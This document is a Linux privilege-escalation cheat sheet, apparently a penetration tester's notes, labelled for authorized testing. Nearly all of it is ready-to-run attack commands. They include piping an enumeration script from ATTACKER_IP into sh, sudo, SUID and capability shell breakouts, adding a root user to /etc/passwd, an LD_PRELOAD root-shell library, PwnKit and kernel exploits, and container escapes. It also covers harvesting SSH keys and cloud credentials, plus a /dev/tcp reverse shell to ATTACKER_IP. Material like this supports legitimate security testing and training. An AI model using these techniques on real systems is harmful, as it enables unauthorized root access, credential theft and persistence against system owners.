# Linux Privilege Escalation

Authorized testing only. Enumerate first, then exploit the path the output reveals.

---

## 1. Automated enumeration

```bash
# LinPEAS (most complete). Serve from attacker, pull on victim.
attacker$ python3 -m http.server 80
victim$  curl -s http://ATTACKER_IP/linpeas.sh | sh
victim$  curl -s http://ATTACKER_IP/linpeas.sh | sh -a 2>&1 | tee /tmp/lp.txt   # thorough

# Others
victim$  ./linenum.sh -t
victim$  ./lse.sh -l1                    # linux-smart-enumeration
victim$  ./pspy64                         # watch processes/cron without root
```

## 2. Manual system / context enumeration

```bash
id; whoami; groups
hostname; uname -a; cat /etc/os-release
cat /proc/version
cat /etc/issue
sudo -V                                   # sudo version (CVE lookup)
arch; lscpu
env; cat /etc/profile; cat ~/.bashrc ~/.bash_profile 2>/dev/null
history; cat ~/.bash_history
cat /etc/passwd; cat /etc/group
cat /etc/shadow 2>/dev/null               # if readable = instant win
ls -la /etc/shadow /etc/passwd
getcap -r / 2>/dev/null                   # file capabilities
```

Users with shells / home dirs worth looting:
```bash
grep -vE "nologin|false" /etc/passwd
ls -la /home/*; ls -la /root 2>/dev/null
```

## 3. Sudo rights  (the #1 fast win)

```bash
sudo -l                                   # what can this user run as root?
sudo -l -l                                # verbose
```
- Any entry → cross-reference **GTFOBins** for the `sudo` breakout.
- `(ALL : ALL) NOPASSWD: /path/bin` → check GTFOBins for `bin`.
- Common breakouts once allowed via sudo:
```bash
sudo vim -c ':!/bin/sh'
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/profile        # then  !/bin/sh
sudo nmap --interactive       # old; then  !sh
sudo env /bin/sh
sudo python3 -c 'import os; os.system("/bin/sh")'
sudo perl -e 'exec "/bin/sh";'
```
- `LD_PRELOAD` / `LD_LIBRARY_PATH` kept via `env_keep`:
```bash
# compile shell.so that spawns setuid shell, then:
sudo LD_PRELOAD=/tmp/shell.so <allowed_binary>
```

### sudo CVEs to check by version
- **CVE-2021-3156 (Baron Samedit)** heap overflow — sudo < 1.9.5p2.
  `sudoedit -s '\' $(python3 -c 'print("A"*1000)')` → segfault = likely vuln.
- **CVE-2019-14287** — `sudo -u#-1 <cmd>` runs as root when Runas allows non-root.
- **CVE-2023-22809 (sudoedit)** — abuse `EDITOR`/`SUDO_EDITOR` to edit arbitrary file.

## 4. SUID / SGID binaries

```bash
find / -perm -4000 -type f 2>/dev/null                 # SUID
find / -perm -2000 -type f 2>/dev/null                 # SGID
find / -perm -u=s -type f 2>/dev/null -exec ls -la {} \;
```
- Cross-reference each unusual binary against **GTFOBins** (`suid` function).
- Classic SUID breakouts:
```bash
./find . -exec /bin/sh -p \; -quit
bash -p                        # if /bin/bash itself is SUID
cp /bin/bash /tmp/bash; chmod +s /tmp/bash   # if you got root once
env /tmp/bash -p
# nmap, vim, less, more, nano, cp, mv, awk, python, perl, tar, zip, systemctl ... all have GTFOBins SUID paths
```
- Shared object hijack: `strace -v -f -e trace=file ./suidbin 2>&1 | grep -i -E "open|stat" | grep -i ENOENT`
  → if it loads a missing `.so` from a writable path, drop a malicious one.

## 5. Capabilities

```bash
getcap -r / 2>/dev/null
```
- `cap_setuid+ep` on python/perl/ruby etc. = root:
```bash
./python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
./perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/sh";'
```
- `cap_dac_read_search` → read any file (e.g. `/etc/shadow`).

## 6. Cron jobs

```bash
cat /etc/crontab; ls -la /etc/cron.*; crontab -l; ls -la /var/spool/cron*
cat /etc/cron.d/*
grep -R "CRON" /var/log/syslog 2>/dev/null
./pspy64                               # catch cron running as root in real time
```
- Root cron calls a **writable script** → overwrite it with a reverse shell.
- Root cron uses a **relative path / wildcard / writable PATH** → inject.
- Wildcard injection (e.g. `tar * ` in a root cron in a writable dir):
```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > runme.sh
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh runme.sh"
```

## 7. Writable files / weak permissions

```bash
# World-writable files & dirs
find / -writable -type d 2>/dev/null
find / -perm -o+w -type f 2>/dev/null | grep -vE "^/proc|^/sys"
# Writable files owned by root
find / -user root -perm -o+w -type f 2>/dev/null

# /etc/passwd writable → add a root user
openssl passwd -1 -salt x pass123        # or: perl -le 'print crypt("pass123","aa")'
echo 'hacker:$1$x$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker

# Writable /etc/sudoers or /etc/sudoers.d/*
echo 'USER ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers.d/pwn
```

## 8. Services / PATH / internal ports

```bash
ps aux | grep root
ss -tulpn; netstat -tulpn 2>/dev/null     # internal-only services to pivot into
cat /etc/passwd | grep -i service
# Service binary writable or PATH hijackable?
ls -la $(which SERVICE_BIN)
echo $PATH                                # writable dir early in PATH = hijack
```

## 9. NFS root squash

```bash
cat /etc/exports; showmount -e TARGET_IP
# If an export has no_root_squash:
attacker# mount -o rw TARGET_IP:/share /mnt
attacker# cp /bin/bash /mnt/bash; chmod +s /mnt/bash
victim$  /share/bash -p
```

## 10. Kernel exploits (last resort — can crash the box)

```bash
uname -a; cat /proc/version
# Match kernel/distro to a known exploit:
searchsploit linux kernel X.Y
# Classics (verify applicability first):
#   DirtyCow      CVE-2016-5195   kernel < 4.8.3
#   DirtyPipe     CVE-2022-0847   5.8 <= kernel < 5.16.11 / 5.15.25 / 5.10.102
#   PwnKit (pkexec) CVE-2021-4034 polkit — almost universal:
./PwnKit            # or compile cve-2021-4034 exploit.c
#   Looney Tunables CVE-2023-4911 glibc ld.so
#   GameOver(lay)   CVE-2023-2640/32629  Ubuntu overlayfs
#   nf_tables       CVE-2024-1086
```

## 11. Containers / Docker / LXD group

```bash
id | grep -E "docker|lxd"
# docker group = root:
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# lxd/lxc group:
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host disk source=/ path=/mnt/root recursive=true
lxc start privesc; lxc exec privesc /bin/sh   # /mnt/root = host /
# Container breakout checks
cat /proc/1/cgroup; ls -la /.dockerenv
capsh --print                                  # look for dangerous caps
mount | grep -i docker
```

## 12. Credential / secret hunting

```bash
grep -RiaE "password|passwd|pwd|secret|api[_-]?key|token" /etc /opt /var/www /home 2>/dev/null
find / -name "*.conf" -o -name "*.config" -o -name "*.env" 2>/dev/null
cat ~/.ssh/id_* ~/.ssh/authorized_keys 2>/dev/null
find / -name "id_rsa" -o -name "id_ed25519" -o -name "*.pem" 2>/dev/null
cat ~/.aws/credentials ~/.git-credentials ~/.netrc 2>/dev/null
cat /var/www/html/wp-config.php /var/www/*/config*.php 2>/dev/null   # DB creds
history; cat /home/*/.*history 2>/dev/null
find / -name "*.bak" -o -name "*.old" -o -name "*.save" 2>/dev/null
mysql -u root -p''; psql -U postgres                 # try blank/reused creds
```

## 13. Spawn / stabilize a shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# then: Ctrl-Z ;  stty raw -echo; fg ;  export TERM=xterm
script -qc /bin/bash /dev/null
# Reverse shell (listener: attacker$ nc -lvnp 443)
bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1
# others: busybox nc / mkfifo / socat / python / perl — see post-exploitation.md
```

---

## 14. More escalation vectors

### systemd services & timers
```bash
# Writable unit files executed as root
find /etc/systemd /lib/systemd /run/systemd -name "*.service" -writable 2>/dev/null
systemctl list-timers --all
# Edit a writable root service -> add:  ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb'
systemctl daemon-reload && systemctl restart <unit>
# A writable service referenced by a root timer = same win.
```

### PATH hijacking (worked example)
```bash
# Root script/binary calls another binary by name (no absolute path) and you control an early PATH dir:
echo $PATH
cat > /tmp/evil/service <<'X'
#!/bin/bash
cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash
X
chmod +x /tmp/evil/service
export PATH=/tmp/evil:$PATH     # when the root process runs `service`, yours fires
/tmp/rootbash -p
```

### LD_PRELOAD / LD_LIBRARY_PATH (sudo env_keep)
```c
// shell.c  ->  gcc -fPIC -shared -o /tmp/shell.so shell.c -nostartfiles
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
void _init(){ unsetenv("LD_PRELOAD"); setuid(0); setgid(0); system("/bin/bash -p"); }
```
```bash
sudo -l                                   # look for  env_keep+=LD_PRELOAD
sudo LD_PRELOAD=/tmp/shell.so <allowed_cmd>
# Missing-library hijack on a SUID binary:
ldd /path/suidbin ; # drop a malicious .so where it searches a writable path
```

### pkexec / Polkit — PwnKit (CVE-2021-4034)
```bash
ls -l /usr/bin/pkexec        # SUID & present on almost every distro pre-2022
./PwnKit                     # or compile the public cve-2021-4034 PoC
# Polkit CVE-2021-3560 (dbus race) is an alternative on some versions.
```

### sudo token reuse / caching
```bash
sudo -n true 2>/dev/null && echo "cached sudo token present"   # reuse without password
# If you can ptrace a shell that has a valid token: inject and run sudo (e.g. sudo-inject / nsjail tricks).
```

### SSH / tmux / screen hijacking
```bash
# SSH agent forwarding left open
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.NNN ssh-add -l
# Attach to another user's root tmux/screen if the socket is accessible
screen -ls ; screen -x root/<session>
tmux -S /tmp/tmux-0/default attach
```

### Capabilities quick wins
```bash
getcap -r / 2>/dev/null
# cap_setuid    -> setuid(0) then shell (python/perl/ruby above)
# cap_dac_read_search / cap_dac_override -> read any file (shadow) / write any file
# cap_sys_admin / cap_sys_ptrace -> container escape / inject into root process
# cap_sys_module -> load a kernel module (insmod a reverse-root module)
```

### Container escapes (more)
```bash
# Privileged container: mount the host disk
fdisk -l ; mount /dev/sda1 /mnt ; chroot /mnt
# cgroup release_agent escape (privileged / cap_sys_admin)
# write a release_agent that runs a payload on the host; see release_agent PoCs
# Exposed docker socket
ls -la /var/run/docker.sock && docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host sh
# /proc of host mounted, or host PID namespace (nsenter)
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

### Mail, backups, and juicy files
```bash
ls -la /var/mail /var/spool/mail
find / \( -name "*.bak" -o -name "*.old" -o -name "*~" -o -name "*.save" \) 2>/dev/null
find / -name "authorized_keys" -o -name "*.kdbx" -o -name "*.ovpn" 2>/dev/null
grep -RiaE "BEGIN (RSA|OPENSSH|EC) PRIVATE KEY" / 2>/dev/null
```
